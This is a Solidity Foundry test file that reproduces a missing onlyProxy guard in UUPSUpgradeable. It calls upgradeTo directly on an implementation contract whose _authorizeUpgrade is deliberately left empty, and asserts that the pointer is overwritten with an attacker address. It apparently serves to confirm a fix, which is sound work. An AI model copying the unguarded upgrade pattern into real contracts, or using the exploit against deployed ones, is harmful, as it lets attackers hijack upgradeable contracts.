// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../contracts/proxy/utils/UUPSUpgradeable.sol";

// Concrete implementation with no access restriction on upgrades, so the only
// thing standing between an attacker and the upgrade is the (missing) proxy
// guard on upgradeTo.
contract ImplUnderTest is UUPSUpgradeable {
    function _authorizeUpgrade(address) internal override {}
}

// Helper whose receive() tries to upgrade the implementation directly (i.e. the
// implementation contract itself, not a proxy). It is poked with a value-only
// low-level call so that a revert inside (the fixed guard) does NOT bubble up
// into the test; instead the implementation's stored pointer is left untouched
// and the assertion below is what detects the difference.
contract DirectUpgrader {
    UUPSUpgradeable private immutable target;
    address private immutable newImpl;

    constructor(UUPSUpgradeable _target, address _newImpl) {
        target = _target;
        newImpl = _newImpl;
    }

    receive() external payable {
        target.upgradeTo(newImpl);
    }
}

contract OnlyProxyTest is Test {
    UUPSUpgradeable internal impl;
    address internal attackerImpl;

    function setUp() public {
        impl = UUPSUpgradeable(address(new ImplUnderTest()));
        attackerImpl = address(0xBEEF);
    }

    // Proof: upgradeTo is callable on the implementation contract itself.
    // On the vulnerable code the direct call succeeds and overwrites the
    // implementation's stored implementation pointer with an attacker-chosen
    // address. On the fixed code the onlyProxy guard makes the direct call
    // revert, the revert is swallowed by the value-only poke, the stored
    // pointer stays zero, and this assertion fails.
    function test_implementationUpgradedDirectly() public {
        DirectUpgrader upgrader = new DirectUpgrader(impl, attackerImpl);
        payable(address(upgrader)).call{value: 0}("");
        assertEq(impl.getImpl(), attackerImpl);
    }

    // Sanity: a fresh implementation starts with a zero implementation pointer.
    function test_freshImplementationPointerIsZero() public {
        UUPSUpgradeable fresh = UUPSUpgradeable(address(new ImplUnderTest()));
        assertEq(fresh.getImpl(), address(0));
    }
}
